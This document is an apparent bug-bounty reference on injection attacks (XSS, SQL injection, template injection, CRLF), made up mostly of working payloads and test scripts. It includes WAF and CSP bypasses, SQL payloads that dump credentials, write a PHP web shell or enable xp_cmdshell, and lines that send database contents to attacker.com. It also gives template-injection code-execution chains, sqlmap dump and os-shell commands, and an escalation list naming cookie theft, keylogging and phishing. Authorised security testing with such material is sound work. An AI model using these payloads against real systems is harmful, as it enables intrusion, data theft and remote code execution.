# Injection Attack Patterns - Unified Reference (XSS, SQLi, SSTI, CRLF, Header Injection)

## Overview

This reference covers all injection attack patterns where user-controlled input is interpreted as code, markup, or control characters by the server or client. Each section includes detection logic, context-specific payloads, WAF bypass techniques, and testing procedures.

---

# Part 1: Cross-Site Scripting (XSS)

## 1.1 Reflected XSS

**Pattern**: User input is immediately reflected in the HTTP response without proper encoding.

### Detection Flow

```
1. IDENTIFY REFLECTION POINTS
   ├── Submit unique canary in each parameter: xss_canary_12345
   ├── Search response body for canary
   ├── Note ALL reflection points and their contexts
   └── Parameters to test: query, path, fragment, headers (Referer, User-Agent)

2. DETERMINE CONTEXT
   ├── HTML body:     <div>REFLECTED</div>
   ├── HTML attribute: <input value="REFLECTED">
   ├── JavaScript:    var x = "REFLECTED";
   ├── URL context:   <a href="REFLECTED">
   ├── CSS context:   style="background: REFLECTED"
   ├── Comment:       <!-- REFLECTED -->
   └── JSON response: {"key": "REFLECTED"}

3. TEST ENCODING/FILTERING
   ├── Submit: <>"'&/\`(){}[]|;:
   ├── Check which characters are encoded, stripped, or passed through
   └── Determine viable payload based on allowed characters

4. CRAFT CONTEXT-SPECIFIC PAYLOAD
```

### Context-Specific Payloads

#### HTML Body Context

```html
<!-- Basic -->
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<body onload=alert(document.domain)>
<details open ontoggle=alert(document.domain)>
<marquee onstart=alert(document.domain)>
<video><source onerror=alert(document.domain)>
<audio src=x onerror=alert(document.domain)>
<input onfocus=alert(document.domain) autofocus>
<select autofocus onfocus=alert(document.domain)>
<textarea autofocus onfocus=alert(document.domain)>
<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(domain) src=1>">
```

#### HTML Attribute Context

```html
<!-- Breaking out of attribute -->
" onmouseover="alert(document.domain)
" onfocus="alert(document.domain)" autofocus="
" autofocus onfocus="alert(document.domain)

<!-- If inside event handler -->
'-alert(document.domain)-'
&apos;-alert(document.domain)-&apos;

<!-- If inside href/src attribute -->
javascript:alert(document.domain)
data:text/html,<script>alert(document.domain)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+

<!-- If inside style attribute -->
expression(alert(document.domain))  /* IE only */
```

#### JavaScript Context

```javascript
// String context: var x = "REFLECTED";
"-alert(document.domain)-"
";alert(document.domain)//
';alert(document.domain)//
\";alert(document.domain)//

// Template literal: var x = `REFLECTED`;
${alert(document.domain)}
`-alert(document.domain)-`

// Integer context: var x = REFLECTED;
1;alert(document.domain)//

// Inside JSON.parse or similar
</script><script>alert(document.domain)</script>

// Inside single-quoted string with backslash escaping
\'-alert(document.domain)//

// If inside a function argument
),alert(document.domain)//
```

#### URL Context

```html
<!-- href/src attribute -->
javascript:alert(document.domain)
jAvAsCrIpT:alert(document.domain)
java%0ascript:alert(document.domain)
java%0dscript:alert(document.domain)
java%09script:alert(document.domain)

<!-- data: URI -->
data:text/html,<script>alert(document.domain)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+

<!-- Redirect-based -->
//evil.com
/\evil.com
```

### Reflected XSS Test Script

```bash
#!/bin/bash
TARGET="https://target.com/search"
PARAM="q"

echo "=== Reflected XSS Test ==="

# Step 1: Test reflection
CANARY="xss$(date +%s)"
RESPONSE=$(curl -s "${TARGET}?${PARAM}=${CANARY}")
if echo "$RESPONSE" | grep -q "$CANARY"; then
  echo "[+] Input reflected in response"

  # Find context
  CONTEXT=$(echo "$RESPONSE" | grep -oP ".{0,40}${CANARY}.{0,40}" | head -3)
  echo "  Context: $CONTEXT"
else
  echo "[-] Input not reflected"
  exit 0
fi

# Step 2: Test character encoding
SPECIAL='<>"'"'"'&/\\`(){}[]|;:'
ENCODED=$(curl -s "${TARGET}?${PARAM}=${SPECIAL}" | grep -c '<>')
echo "  Unencoded < >: $ENCODED occurrences"

# Step 3: Test payloads
PAYLOADS=(
  '<script>alert(1)</script>'
  '<img src=x onerror=alert(1)>'
  '"><img src=x onerror=alert(1)>'
  "'-alert(1)-'"
  '<svg/onload=alert(1)>'
  '{{7*7}}'
)

for payload in "${PAYLOADS[@]}"; do
  ENCODED_PAYLOAD=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")
  RESP=$(curl -s "${TARGET}?${PARAM}=${ENCODED_PAYLOAD}")
  if echo "$RESP" | grep -qF "$payload"; then
    echo "[VULN] Payload reflected unencoded: $payload"
  fi
done
```

## 1.2 Stored XSS

**Pattern**: User input is stored and later rendered to other users without encoding.

### Common Stored XSS Locations

```
- User profile fields (name, bio, website, location)
- Comments / reviews / messages
- File names (uploaded files)
- Forum posts / articles
- Support tickets
- Shared documents / notes
- Webhook URLs / callback URLs
- Custom field names in settings
- Team/organization names
- Email templates / notification templates
```

### Testing Flow

```bash
# Step 1: Identify storage+retrieval endpoints
# Input: POST /api/profile (name field)
# Output: GET /users/123 (profile page)

# Step 2: Store XSS payload
curl -s -X PUT https://target.com/api/profile \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name": "<img src=x onerror=alert(document.domain)>"}'

# Step 3: Verify rendering (as another user)
curl -s https://target.com/users/123 | grep "onerror"

# Step 4: Check all render locations
# The stored value might appear in:
# - Profile page
# - Comments section
# - User list / search results
# - Admin panel
# - Email notifications
# - PDF exports
# - API responses consumed by other frontends
```

## 1.3 DOM-Based XSS

**Pattern**: Client-side JavaScript uses untrusted data (source) in a dangerous function (sink).

### Sources and Sinks

```javascript
// === SOURCES (user-controllable data) ===
document.URL
document.documentURI
document.referrer
document.baseURI
location.href
location.search
location.hash
location.pathname
window.name
document.cookie
localStorage.getItem()
sessionStorage.getItem()
postMessage data
IndexedDB data
Web SQL data

// === SINKS (dangerous functions) ===
// HTML injection sinks
element.innerHTML = source
element.outerHTML = source
document.write(source)
document.writeln(source)

// JavaScript execution sinks
eval(source)
setTimeout(source, ...)
setInterval(source, ...)
new Function(source)
window.execScript(source)   // IE

// URL-based sinks
location.href = source
location.assign(source)
location.replace(source)
window.open(source)

// jQuery sinks
$(source)
$.html(source)
$.append(source)
$.prepend(source)
$.after(source)
$.before(source)
```

### DOM XSS Detection

```bash
# Search JavaScript files for dangerous patterns
curl -s https://target.com/static/app.js | grep -nE \
  'innerHTML|outerHTML|document\.write|\.html\(|eval\(|setTimeout\(|setInterval\(' \
  | head -20

# Check for location.hash usage
curl -s https://target.com/static/app.js | grep -nE \
  'location\.(hash|search|href)|document\.(URL|referrer|cookie)' \
  | head -20

# Test location.hash based DOM XSS
# Visit: https://target.com/page#<img src=x onerror=alert(1)>
```

## 1.4 CSP Bypass Techniques

```bash
# 1. Check current CSP
curl -sI https://target.com/ | grep -i "content-security-policy"

# Common CSP bypass techniques:

# Bypass 1: unsafe-inline is present
# If: script-src 'unsafe-inline'
# Payload: <script>alert(1)</script>  (just works)

# Bypass 2: Whitelisted CDN with JSONP
# If: script-src cdn.jsdelivr.net
# Payload: <script src="https://cdn.jsdelivr.net/npm/angular@1.6.0/angular.min.js"></script>
#          <div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>

# Bypass 3: Whitelisted domain with open redirect
# If: script-src target.com
# Use: <script src="/redirect?url=//evil.com/xss.js"></script>

# Bypass 4: base-uri not set
# <base href="https://evil.com/">
# All relative script/resource URLs now load from evil.com

# Bypass 5: object-src not set
# <object data="data:text/html,<script>alert(1)</script>">

# Bypass 6: JSONP endpoints on whitelisted domain
# <script src="https://whitelisted.com/api/jsonp?callback=alert(1)//">

# Bypass 7: Angular/Vue/React template injection on whitelisted domain
# Angular: {{constructor.constructor('alert(1)')()}}
# Vue: {{_c.constructor('alert(1)')()}}

# Bypass 8: script-src 'self' with file upload
# Upload JS file → <script src="/uploads/evil.js"></script>

# Bypass 9: policy injection via reflected CSP
# If CSP header reflects input: inject script-src 'unsafe-inline'; into CSP

# Bypass 10: Dangling markup
# <img src="https://evil.com/steal?data=
# Captures everything until next closing quote
```

## 1.5 WAF Bypass Payloads

```html
<!-- Case variation -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x ONERROR=alert(1)>

<!-- Encoding -->
<img src=x onerror=\u0061\u006c\u0065\u0072\u0074(1)>
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;(1)>

<!-- Event handlers without parentheses -->
<img src=x onerror=alert`1`>
<img src=x onerror=top['al'+'ert'](1)>
<img src=x onerror=window['alert'](1)>
<img src=x onerror=self['alert'](1)>

<!-- No alert keyword -->
<img src=x onerror=confirm(1)>
<img src=x onerror=prompt(1)>
<img src=x onerror=print()>
<img src=x onerror=top[/al/.source+/ert/.source](1)>

<!-- Tag obfuscation -->
<svg/onload=alert(1)>
<svg	onload=alert(1)>
<svg%0aonload=alert(1)>
<svg%0donload=alert(1)>
<svg%09onload=alert(1)>

<!-- Uncommon tags -->
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<meter onmouseover=alert(1)>0</meter>
<isindex action=javascript:alert(1) type=image>
<xss onclick=alert(1)>click</xss>

<!-- Double encoding -->
%253Cscript%253Ealert(1)%253C/script%253E

<!-- Null bytes -->
<scr%00ipt>alert(1)</scr%00ipt>

<!-- Comment bypass -->
<script>/**/alert(1)/**/</script>
<script>al/**/ert(1)</script>
```

---

# Part 2: SQL Injection (SQLi)

## 2.1 Detection

```bash
#!/bin/bash
# SQLi detection probes
TARGET="https://target.com/api/search"
PARAM="q"

PROBES=(
  "'"           # Single quote - error?
  "''"          # Double single quote - different error?
  "' OR '1'='1"  # Boolean true
  "' OR '1'='2"  # Boolean false (compare with above)
  "' AND '1'='1"
  "1 OR 1=1"
  "1' ORDER BY 1--"
  "1' ORDER BY 100--"  # Error if < 100 columns
  "1 AND SLEEP(5)--"   # Time-based
  "1'; WAITFOR DELAY '0:0:5'--"  # MSSQL time-based
)

echo "=== SQLi Detection ==="
for probe in "${PROBES[@]}"; do
  ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"$probe\"))")
  START=$(date +%s%N)
  STATUS=$(curl -s -o /tmp/sqli_resp.txt -w "%{http_code}" \
    "${TARGET}?${PARAM}=${ENCODED}")
  END=$(date +%s%N)
  ELAPSED=$(( (END - START) / 1000000 ))
  SIZE=$(wc -c < /tmp/sqli_resp.txt)

  echo "Probe: '$probe' -> HTTP $STATUS, ${SIZE}B, ${ELAPSED}ms"
done
```

## 2.2 Database-Specific Payloads

### MySQL

```sql
-- Error-based
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- -
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT database())),1)-- -

-- Union-based
' UNION SELECT NULL,NULL,NULL-- -                    -- Find column count
' UNION SELECT 1,2,3-- -                             -- Find visible columns
' UNION SELECT 1,database(),3-- -                    -- Get database name
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3 FROM users-- -

-- Boolean-based blind
' AND (SELECT SUBSTRING(database(),1,1))='a'-- -
' AND (SELECT ASCII(SUBSTRING(database(),1,1)))>97-- -

-- Time-based blind
' AND IF(1=1,SLEEP(5),0)-- -
' AND IF((SELECT SUBSTRING(database(),1,1))='a',SLEEP(5),0)-- -
' AND BENCHMARK(5000000,SHA1('test'))-- -

-- Out-of-band (requires DNS/HTTP callback)
' AND LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))-- -

-- Stacked queries (if supported)
'; CREATE TABLE pwned(data TEXT)-- -

-- File read/write (if FILE privilege)
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' INTO OUTFILE '/var/www/html/shell.php' FIELDS TERMINATED BY '<?php system($_GET["c"]);?>'-- -
```

### PostgreSQL

```sql
-- Error-based
' AND 1=CAST((SELECT version()) AS INT)-- -
' AND 1=1/(SELECT 0 FROM pg_sleep(5))-- -

-- Union-based
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,current_database(),3-- -
' UNION SELECT 1,string_agg(table_name,','),3 FROM information_schema.tables WHERE table_schema='public'-- -
' UNION SELECT 1,string_agg(column_name,','),3 FROM information_schema.columns WHERE table_name='users'-- -

-- Time-based blind
' AND (SELECT pg_sleep(5))-- -
' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -

-- Out-of-band
'; COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/?data='||current_database()-- -

-- RCE via extensions
'; CREATE EXTENSION IF NOT EXISTS dblink; SELECT dblink_connect('host=attacker.com dbname=test')-- -

-- File read
' UNION SELECT 1,pg_read_file('/etc/passwd'),3-- -
```

### MSSQL

```sql
-- Error-based
' AND 1=CONVERT(INT,(SELECT @@version))-- -
' AND 1=CONVERT(INT,(SELECT DB_NAME()))-- -

-- Union-based
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,DB_NAME(),3-- -
' UNION SELECT 1,STRING_AGG(name,','),3 FROM sys.tables-- -

-- Time-based blind
'; WAITFOR DELAY '0:0:5'-- -
' AND IF(1=1, WAITFOR DELAY '0:0:5', 0)-- -

-- Stacked queries (MSSQL supports by default)
'; EXEC xp_cmdshell 'whoami'-- -
'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami'-- -

-- Out-of-band
'; EXEC master..xp_dirtree '\\attacker.com\share'-- -

-- OLE Automation
'; DECLARE @o INT; EXEC sp_oacreate 'ADODB.Stream', @o OUTPUT-- -
```

### Oracle

```sql
-- Error-based
' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual))-- -
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))-- -

-- Union-based (Oracle requires FROM dual)
' UNION SELECT NULL,NULL,NULL FROM dual-- -
' UNION SELECT 1,user,3 FROM dual-- -
' UNION SELECT 1,LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name),3 FROM all_tables WHERE owner='SCHEMA'-- -

-- Time-based blind
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -

-- Out-of-band
' AND UTL_HTTP.REQUEST('http://attacker.com/?data='||user)=1-- -
' AND UTL_INADDR.GET_HOST_ADDRESS(user||'.attacker.com')='1'-- -
```

### SQLite

```sql
-- Union-based
' UNION SELECT 1,sql,3 FROM sqlite_master-- -
' UNION SELECT 1,group_concat(name),3 FROM sqlite_master WHERE type='table'-- -
' UNION SELECT 1,group_concat(sql),3 FROM sqlite_master WHERE type='table'-- -

-- Boolean-based blind
' AND (SELECT unicode(substr(sql,1,1)) FROM sqlite_master)>100-- -

-- Time-based (limited)
' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -

-- File read via load_extension (if enabled)
' UNION SELECT 1,load_extension('/tmp/evil.so'),3-- -
```

## 2.3 SQLi WAF Bypass

```sql
-- Comment-based bypass
/**/SELECT/**/1/**/FROM/**/users
SELECT/**/password/**/FROM/**/users

-- Case variation
SeLeCt 1 FrOm users
select 1 from users

-- Unicode/URL encoding
%53%45%4C%45%43%54   -- SELECT
%73elect               -- select with encoded 's'
SEL%45CT               -- partial encoding

-- Whitespace alternatives
SELECT\t1\tFROM\tusers   -- tab
SELECT%0a1%0aFROM%0ausers -- newline
SELECT(1)FROM(users)       -- parentheses as delimiters
SELECT+1+FROM+users        -- plus signs

-- String concatenation (to avoid keyword detection)
SEL'+'ECT       -- MSSQL
SEL''ECT        -- Some cases
CONCAT('SEL','ECT')

-- Inline comments (MySQL)
/*!50000SELECT*/ 1 FROM users
SELECT /*!password*/ FROM /*!users*/

-- Hex encoding (MySQL)
SELECT 0x61646d696e   -- 'admin' in hex
SELECT X'61646d696e'

-- CHAR function
SELECT CHAR(97,100,109,105,110)  -- 'admin'

-- No quotes needed
SELECT * FROM users WHERE id = 1
SELECT * FROM users WHERE username = 0x61646d696e  -- hex for 'admin'

-- Double URL encoding
%2527  -- becomes %27 after first decode, then ' after second
%252f  -- becomes /
```

## 2.4 sqlmap Usage

```bash
# Basic usage
sqlmap -u "https://target.com/search?q=test" -p q

# With authentication
sqlmap -u "https://target.com/api/search?q=test" \
  --headers="Authorization: Bearer TOKEN"

# POST request
sqlmap -u "https://target.com/api/login" \
  --data="username=admin&password=test" -p username

# JSON body
sqlmap -u "https://target.com/api/search" \
  --data='{"query":"test"}' \
  --headers="Content-Type: application/json"

# Through proxy (Burp)
sqlmap -u "https://target.com/search?q=test" \
  --proxy="http://127.0.0.1:8080"

# Enumerate databases
sqlmap -u "https://target.com/search?q=test" --dbs

# Enumerate tables
sqlmap -u "https://target.com/search?q=test" -D dbname --tables

# Dump table
sqlmap -u "https://target.com/search?q=test" -D dbname -T users --dump

# OS shell (if possible)
sqlmap -u "https://target.com/search?q=test" --os-shell

# Specific technique
sqlmap -u "https://target.com/search?q=test" --technique=T  # Time-based only
sqlmap -u "https://target.com/search?q=test" --technique=B  # Boolean-based only

# Risk and level
sqlmap -u "https://target.com/search?q=test" --risk=3 --level=5

# Tamper scripts (WAF bypass)
sqlmap -u "https://target.com/search?q=test" \
  --tamper="space2comment,between,randomcase"

# Common tamper scripts:
# space2comment: spaces → /**/
# between: > → NOT BETWEEN 0 AND
# randomcase: random case for keywords
# charencode: URL-encode all characters
# equaltolike: = → LIKE
# greatest: > → GREATEST
```

---

# Part 3: Server-Side Template Injection (SSTI)

## 3.1 Template Engine Detection Tree

```
Submit: ${7*7}
├── Returns "49" → Possible: Jinja2, Twig, Freemarker, Thymeleaf, EJS
│   ├── Submit: {{7*7}}
│   │   ├── Returns "49" → Jinja2 or Twig
│   │   │   ├── Submit: {{7*'7'}}
│   │   │   │   ├── Returns "7777777" → Jinja2 (Python)
│   │   │   │   └── Returns "49" → Twig (PHP)
│   │   │   └── Submit: {% debug %}
│   │   │       ├── Shows debug info → Jinja2
│   │   │       └── Error → Twig
│   │   └── Returns "{{7*7}}" → Not Jinja2/Twig
│   │       ├── Submit: ${7*7}
│   │       │   ├── Returns "49" → Freemarker, Velocity, EJS, Thymeleaf
│   │       │   └── Check server language to narrow down
│   │       └── Not template injection here
│   └── Returns error → Check error message for engine name
├── Returns "${7*7}" → Try other syntaxes
│   ├── Submit: {{7*7}} → Check Jinja2/Twig/Handlebars
│   ├── Submit: #{7*7} → Check Ruby ERB, Java EL
│   ├── Submit: <%= 7*7 %> → Check ERB, EJS, ASP
│   ├── Submit: #set($x=7*7)${x} → Check Velocity
│   └── Submit: {php}echo 7*7;{/php} → Check Smarty
└── Returns error → Analyze error for engine identification
```

## 3.2 Engine-Specific Payloads

### Jinja2 (Python - Flask/Django)

```python
# Detection
{{7*7}}                    # Returns 49
{{7*'7'}}                  # Returns 7777777
{{config}}                 # Dumps Flask config
{{config.items()}}         # All config items

# Read files
{{''.__class__.__mro__[1].__subclasses__()}}   # List all subclasses
# Find file read class index (varies by Python version)
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('/etc/passwd').read()}}

# RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()}}
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__init__.__globals__['os'].popen('id').read()}}

# Shorter RCE
{{lipsum.__globals__['os'].popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}

# Filter bypass (if _ is blocked)
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')}}
{{''['\x5f\x5fclass\x5f\x5f']}}
```

### Twig (PHP - Symfony)

```php
# Detection
{{7*7}}       # Returns 49
{{7*'7'}}     # Returns 49 (not 7777777 like Jinja2)
{{dump()}}    # Dump variables

# Read files
{{'/etc/passwd'|file_excerpt(0,100)}}
{{source('/etc/passwd')}}

# RCE (Twig 1.x)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# RCE (Twig 2.x+)
{{['id']|filter('system')}}
{{['id']|map('system')}}
{{['id']|reduce('system')}}
{{['cat /etc/passwd']|filter('exec')}}

# RCE via __toString
{{app.request.server.get('DOCUMENT_ROOT')}}
```

### Freemarker (Java)

```java
# Detection
${7*7}        # Returns 49
${.now}       # Returns current date

# RCE
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${ObjectConstructor("java.lang.Runtime").getRuntime().exec("id")}
[#assign ex="freemarker.template.utility.Execute"?new()]${ex("id")}

# File read
${ObjectConstructor("java.io.FileReader","/etc/passwd")}
```

### Thymeleaf (Java - Spring)

```java
# Detection (URL path-based - common in Spring)
# Access: /page/__${7*7}__
# If returns page with "49" or processes expression

# RCE
${T(java.lang.Runtime).getRuntime().exec('id')}
${#rt = @java.lang.Runtime@getRuntime(),#rt.exec('id')}

# SpEL (Spring Expression Language)
${T(java.lang.System).getenv()}
${T(java.lang.Runtime).getRuntime().exec(new String[]{'id'})}

# Thymeleaf specific
[[${7*7}]]
[(${7*7})]
```

### ERB (Ruby)

```ruby
# Detection
<%= 7*7 %>     # Returns 49

# RCE
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read %>
<%= require 'open3'; Open3.capture2('id')[0] %>

# File read
<%= File.read('/etc/passwd') %>
```

### EJS (JavaScript/Node.js)

```javascript
# Detection
<%= 7*7 %>     # Returns 49

# RCE
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
<%= require('child_process').execSync('id') %>

# In some versions
<%- include('/etc/passwd') %>
```

### Velocity (Java)

```java
# Detection
#set($x = 7*7)${x}    # Returns 49

# RCE
#set($s="")
#set($rt=$s.class.forName("java.lang.Runtime"))
#set($chr=$s.class.forName("java.lang.Character"))
#set($str=$s.class.forName("java.lang.String"))
#set($ex=$rt.getRuntime().exec("id"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

## 3.3 Blind SSTI Detection

```bash
# When output is not directly visible, use time-based or error-based detection

# Time-based (Jinja2)
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__init__.__globals__['time'].sleep(5)}}

# Time-based (Twig)
{{['sleep 5']|filter('system')}}

# Time-based (Freemarker)
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("sleep 5")}

# Error-based: cause distinct error
{{1/0}}       # Division by zero
{{raise}}     # Raise error
${bad}        # Undefined variable

# DNS/HTTP callback
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('curl http://callback.attacker.com',shell=True).communicate()}}
```

---

# Part 4: CRLF Injection

## 4.1 Detection

```bash
#!/bin/bash
# CRLF injection detection
TARGET="https://target.com"

# Common injection points: redirect URLs, header values
ENDPOINTS=(
  "/redirect?url=http://example.com"
  "/login?next=/"
  "/search?q=test"
  "/api/callback?return=/"
)

PAYLOADS=(
  "%0d%0aInjected-Header:true"
  "%0aInjected-Header:true"
  "%0dInjected-Header:true"
  "%E5%98%8A%E5%98%8DInjected-Header:true"   # Unicode CRLF
  "\r\nInjected-Header:true"
  "%5cr%5cnInjected-Header:true"
  "%250d%250aInjected-Header:true"  # Double encoding
)

echo "=== CRLF Injection Test ==="
for endpoint in "${ENDPOINTS[@]}"; do
  for payload in "${PAYLOADS[@]}"; do
    # Append payload to parameter value
    URL="${TARGET}${endpoint}${payload}"
    HEADERS=$(curl -sI "$URL")

    if echo "$HEADERS" | grep -qi "Injected-Header"; then
      echo "[VULN] $endpoint"
      echo "  Payload: $payload"
      echo "  Response headers contain injected header!"
    fi
  done
done
```

## 4.2 Attack Patterns

### Response Header Injection

```bash
# Inject Set-Cookie header (session fixation)
curl -sI "https://target.com/redirect?url=http://example.com%0d%0aSet-Cookie:%20session=evil"

# Inject Content-Type (MIME type confusion)
curl -sI "https://target.com/redirect?url=http://example.com%0d%0aContent-Type:%20text/html"

# Inject Access-Control-Allow-Origin (CORS bypass)
curl -sI "https://target.com/redirect?url=http://example.com%0d%0aAccess-Control-Allow-Origin:%20*"

# Inject Content-Security-Policy (CSP downgrade)
curl -sI "https://target.com/redirect?url=http://example.com%0d%0aContent-Security-Policy:%20default-src%20*%20'unsafe-inline'"
```

### HTTP Response Splitting

```bash
# Full response splitting - inject entire response body
curl -sI "https://target.com/redirect?url=http://example.com%0d%0a%0d%0a<html><body><script>alert(document.domain)</script></body></html>"

# With proper headers
curl -sI "https://target.com/redirect?url=http://example.com%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>"
```

### Log Injection via CRLF

```bash
# Inject fake log entries
curl -s -H "User-Agent: normal%0d%0a192.168.1.1 - admin [date] \"GET /admin HTTP/1.1\" 200" \
  "https://target.com/"
```

---

# Part 5: Detection Logic (All Injection Types)

## 5.1 Universal Injection Detection Flow

```
FOR EACH INPUT PARAMETER:
  1. CHARACTERIZE
     ├── Type: query, path, header, body (form/JSON/XML), cookie
     ├── Reflected in: response body, response headers, stored output
     └── Context: HTML, JS, SQL query, template, HTTP header

  2. PROBE
     ├── XSS:  test <>"'&;()=  → check encoding in response
     ├── SQLi: test '"\;--     → check for errors/behavior change
     ├── SSTI: test {{7*7}} ${7*7} <%= 7*7 %> → check for "49"
     ├── CRLF: test %0d%0a     → check response headers
     └── Blind: test time delays → measure response time

  3. CONFIRM
     ├── XSS:  execute benign JS (alert, console.log)
     ├── SQLi: extract data (version, database name)
     ├── SSTI: execute benign command (id, whoami)
     ├── CRLF: inject measurable header (X-Test: confirmed)
     └── Compare: known-good vs known-bad input

  4. ESCALATE
     ├── XSS:  steal cookies/tokens, keylog, phish
     ├── SQLi: dump data, file read, RCE
     ├── SSTI: RCE, file read
     ├── CRLF: session fixation, cache poison, XSS
     └── Document: full impact chain
```

## 5.2 Automated Multi-Injection Scanner

```bash
#!/bin/bash
# Quick multi-injection scanner
TARGET_URL="$1"  # e.g., https://target.com/search?q=FUZZ
PARAM_NAME="$2"  # e.g., q

if [ -z "$TARGET_URL" ] || [ -z "$PARAM_NAME" ]; then
  echo "Usage: $0 <url_with_FUZZ> <param_name>"
  exit 1
fi

echo "=== Multi-Injection Scanner ==="
echo "Target: $TARGET_URL"
echo "Parameter: $PARAM_NAME"
echo

# XSS Probes
echo "--- XSS Detection ---"
XSS_CANARY="<x>test</x>"
RESP=$(curl -s "${TARGET_URL//FUZZ/$XSS_CANARY}")
if echo "$RESP" | grep -qF "<x>test</x>"; then
  echo "[VULN] XSS: HTML tags not encoded"
else
  echo "[OK] HTML tags appear to be encoded"
fi

# SQLi Probes
echo "--- SQLi Detection ---"
RESP_NORMAL=$(curl -s "${TARGET_URL//FUZZ/testvalue}")
RESP_SQUOTE=$(curl -s "${TARGET_URL//FUZZ/testvalue'}")
RESP_TRUE=$(curl -s "${TARGET_URL//FUZZ/testvalue' OR '1'='1}")
RESP_FALSE=$(curl -s "${TARGET_URL//FUZZ/testvalue' OR '1'='2}")

HASH_NORMAL=$(echo "$RESP_NORMAL" | md5sum)
HASH_SQUOTE=$(echo "$RESP_SQUOTE" | md5sum)
HASH_TRUE=$(echo "$RESP_TRUE" | md5sum)
HASH_FALSE=$(echo "$RESP_FALSE" | md5sum)

if [ "$HASH_SQUOTE" != "$HASH_NORMAL" ]; then
  echo "[INTERESTING] Single quote changes response (possible SQLi)"
fi
if [ "$HASH_TRUE" != "$HASH_FALSE" ] && [ "$HASH_TRUE" = "$HASH_NORMAL" ]; then
  echo "[VULN] Boolean-based SQLi likely (OR 1=1 matches normal, OR 1=2 differs)"
fi

# SSTI Probes
echo "--- SSTI Detection ---"
SSTI_PROBES=("{{7*7}}" '${7*7}' '<%= 7*7 %>' '#{7*7}')
for probe in "${SSTI_PROBES[@]}"; do
  ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$probe'))")
  RESP=$(curl -s "${TARGET_URL//FUZZ/$ENCODED}")
  if echo "$RESP" | grep -q "49"; then
    echo "[VULN] SSTI detected with payload: $probe"
  fi
done

# CRLF Probes
echo "--- CRLF Detection ---"
CRLF_RESP=$(curl -sI "${TARGET_URL//FUZZ/test%0d%0aX-Injected:true}")
if echo "$CRLF_RESP" | grep -qi "X-Injected"; then
  echo "[VULN] CRLF injection confirmed"
fi

# Time-based SQLi
echo "--- Time-based SQLi ---"
START=$(date +%s%N)
curl -s "${TARGET_URL//FUZZ/1'+AND+SLEEP(5)--+-}" > /dev/null
END=$(date +%s%N)
ELAPSED=$(( (END - START) / 1000000 ))
if [ $ELAPSED -gt 4500 ]; then
  echo "[VULN] Time-based SQLi (MySQL SLEEP) - ${ELAPSED}ms delay"
fi

echo
echo "=== Scan Complete ==="
```

---

## 6. Bounty Ranges (All Injection Types)

| Vulnerability | Typical Bounty | Severity |
|---|---|---|
| Reflected XSS (no user interaction needed) | $500 - $3,000 | Medium |
| Reflected XSS (requires user interaction) | $200 - $1,000 | Low-Medium |
| Stored XSS (affects other users) | $1,000 - $10,000 | High |
| DOM XSS | $500 - $5,000 | Medium-High |
| XSS + CSP bypass | $2,000 - $10,000 | High |
| SQLi (read data) | $2,000 - $10,000 | High |
| SQLi (write data / RCE) | $5,000 - $25,000 | Critical |
